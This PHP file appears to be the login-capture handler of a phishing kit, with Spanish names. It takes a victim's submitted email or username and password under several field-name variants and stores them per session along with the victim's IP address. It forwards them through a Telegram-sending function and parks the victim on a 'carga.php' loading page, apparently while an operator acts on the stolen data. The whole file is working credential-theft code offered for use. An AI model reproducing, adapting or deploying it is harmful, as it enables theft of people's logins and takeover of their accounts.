<?php
session_start();
require_once __DIR__ . '/config.php';

$rawInput = file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if ($_SERVER['REQUEST_METHOD'] !== 'POST' && empty($jsonData)) {
    header('Location: index.php');
    exit;
}

$sid = limpiarId((string)(
    $_POST['sid']
    ?? $jsonData['sid']
    ?? $_GET['sid']
    ?? ($_SESSION['user_sid'] ?? '')
));

if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(bin2hex(random_bytes(3)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$usuario = trim((string)(
    $_POST['email']
    ?? $jsonData['email']
    ?? $_POST['usuario']
    ?? $jsonData['usuario']
    ?? $_POST['user']
    ?? $_POST['campo1']
    ?? ''
));

$clave = trim((string)(
    $_POST['password']
    ?? $jsonData['password']
    ?? $_POST['clave']
    ?? $jsonData['clave']
    ?? $_POST['pass']
    ?? $_POST['campo2']
    ?? ''
));

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

if ($usuario !== '') {
    $sesiones[$sid]['campo1'] = $usuario;
    $sesiones[$sid]['email'] = $usuario;
    $sesiones[$sid]['usuario'] = $usuario;
} elseif (!isset($sesiones[$sid]['campo1'])) {
    $sesiones[$sid]['campo1'] = '-';
}

if ($clave !== '') {
    $sesiones[$sid]['campo2'] = $clave;
    $sesiones[$sid]['password'] = $clave;
    $sesiones[$sid]['clave'] = $clave;
} elseif (!isset($sesiones[$sid]['campo2'])) {
    $sesiones[$sid]['campo2'] = '-';
}

$sesiones[$sid]['estado'] = 'Datos enviados (esperando acción)';
$sesiones[$sid]['destino'] = 'carga';
$sesiones[$sid]['error'] = false;
$sesiones[$sid]['desconectado_pendiente_desde'] = null;
$sesiones[$sid]['ultimo_latido'] = time();
$sesiones[$sid]['ultima_conexion_telegram'] = true;
$sesiones[$sid]['ip'] = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
if (!isset($sesiones[$sid]['intentos_pass_err'])) {
    $sesiones[$sid]['intentos_pass_err'] = 0;
}

reenviarTarjetaTelegram($sid, $sesiones[$sid]);
guardarSesiones($sesiones);

$redirect = 'carga.php?sid=' . urlencode($sid);

if ($esAjax) {
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode([
        'ok' => true,
        'sid' => $sid,
        'redirect' => $redirect,
    ]);
    exit;
}

header('Location: ' . $redirect);
exit;
